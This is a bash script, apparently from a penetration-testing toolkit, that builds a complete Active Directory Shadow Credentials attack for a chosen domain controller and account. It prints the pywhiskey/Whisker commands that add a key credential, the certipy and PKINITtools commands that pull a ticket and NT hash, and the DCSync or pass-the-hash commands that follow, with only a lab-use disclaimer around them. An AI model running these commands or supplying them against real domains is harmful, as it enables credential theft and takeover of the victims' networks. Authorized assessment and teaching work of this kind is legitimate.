#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Shadow Credentials & KeyCredentialLink Abuse
#
# Usage:
#   ./ad_shadow_credentials.sh <DC_IP> <DOMAIN> <TARGET_ACCOUNT> [USER] [PASS]
#
# Example:
#   ./ad_shadow_credentials.sh 10.10.10.10 corp.local 'DC01$' attacker 'Pass123'
#   ./ad_shadow_credentials.sh 10.10.10.10 corp.local 'Administrator' lowuser 'Pass123'
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

DC_IP="${1:-}"
DOMAIN="${2:-}"
TARGET_ACCOUNT="${3:-}"
USER="${4:-}"
PASS="${5:-}"
OUT="/tmp/shadow_$(date +%s)"

if [[ -z "$DC_IP" || -z "$DOMAIN" || -z "$TARGET_ACCOUNT" ]]; then
    echo "Usage: $0 <DC_IP> <DOMAIN> <TARGET_ACCOUNT> [RUN_USER] [RUN_PASS]"
    echo "  Example: $0 10.10.10.10 corp.local 'DC01$' lowuser 'Pass123'"
    echo "  Example: $0 10.10.10.10 corp.local 'Administrator' lowuser 'Pass123'"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║     ACTIVE DIRECTORY SHADOW CREDENTIALS ATTACK          ║"
echo "║     msDS-KeyCredentialLink | PyWhiskey | PKINITtools     ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Domain Controller: $DC_IP"
echo "Target Domain    : $DOMAIN"
echo "Target Object    : $TARGET_ACCOUNT"
echo "Operator User    : ${USER:-<current>}"
echo

# ─────────────────────────────────────────────
# 1. Attack Concept & Prerequisites
# ─────────────────────────────────────────────
label "1. SHADOW CREDENTIALS ATTACK WORKFLOW"
info "Prerequisites: Write access to 'msDS-KeyCredentialLink' on target user or computer object."
echo "  (Common via GenericWrite, GenericAll, WriteProperty, or Account Operators)"
echo

# ─────────────────────────────────────────────
# 2. PyWhiskey / Whisker Execution
# ─────────────────────────────────────────────
label "2. PYWHISKEY / WHISKER COMMAND GENERATOR"

echo -e "${GREEN}[Step 1] Add Certificate Credential to Target Object:${NC}"
echo "  pywhiskey -d '$DOMAIN' -u '$USER' -p '$PASS' --target '$TARGET_ACCOUNT' --action add"
echo "  # Or with Whisker (Windows binary):"
echo "  Whisker.exe add /target:$TARGET_ACCOUNT /domain:$DOMAIN"
echo

echo -e "${GREEN}[Step 2] Authenticate via PKINIT to extract TGT & NTLM Hash:${NC}"
echo "  # Using certipy:"
echo "  certipy auth -pfx <GENERATED_CERT.pfx> -dc-ip $DC_IP"
echo
echo "  # Using gettgtpkinit (PKINITtools):"
echo "  gettgtpkinit.py '$DOMAIN/$TARGET_ACCOUNT' -cert-pfx <CERT.pfx> out.ccache"
echo "  export KRB5CCNAME=out.ccache"
echo "  # Extract NT Hash via PKINIT U2U:"
echo "  getnthash.py -key <AS_REP_KEY> '$DOMAIN/$TARGET_ACCOUNT'"
echo

echo -e "${GREEN}[Step 3] Lateral Movement / DCSync with Obtained Hash:${NC}"
if [[ "$TARGET_ACCOUNT" == *\$ ]]; then
    echo "  # Target is a Computer / DC -> Perform DCSync:"
    echo "  impacket-secretsdump '$DOMAIN/$TARGET_ACCOUNT@$DC_IP' -hashes :<EXTRACTED_NT_HASH> -just-dc"
else
    echo "  # Target is User / Admin -> Pass-The-Hash:"
    echo "  impacket-psexec '$DOMAIN/$TARGET_ACCOUNT@$DC_IP' -hashes :<EXTRACTED_NT_HASH>"
    echo "  evil-winrm -i $DC_IP -u '$TARGET_ACCOUNT' -H '<EXTRACTED_NT_HASH>'"
fi
echo

echo -e "${GREEN}[Step 4] Cleanup / Restore Original msDS-KeyCredentialLink:${NC}"
echo "  pywhiskey -d '$DOMAIN' -u '$USER' -p '$PASS' --target '$TARGET_ACCOUNT' --action clear"
echo

ok "Shadow Credentials attack plan ready."
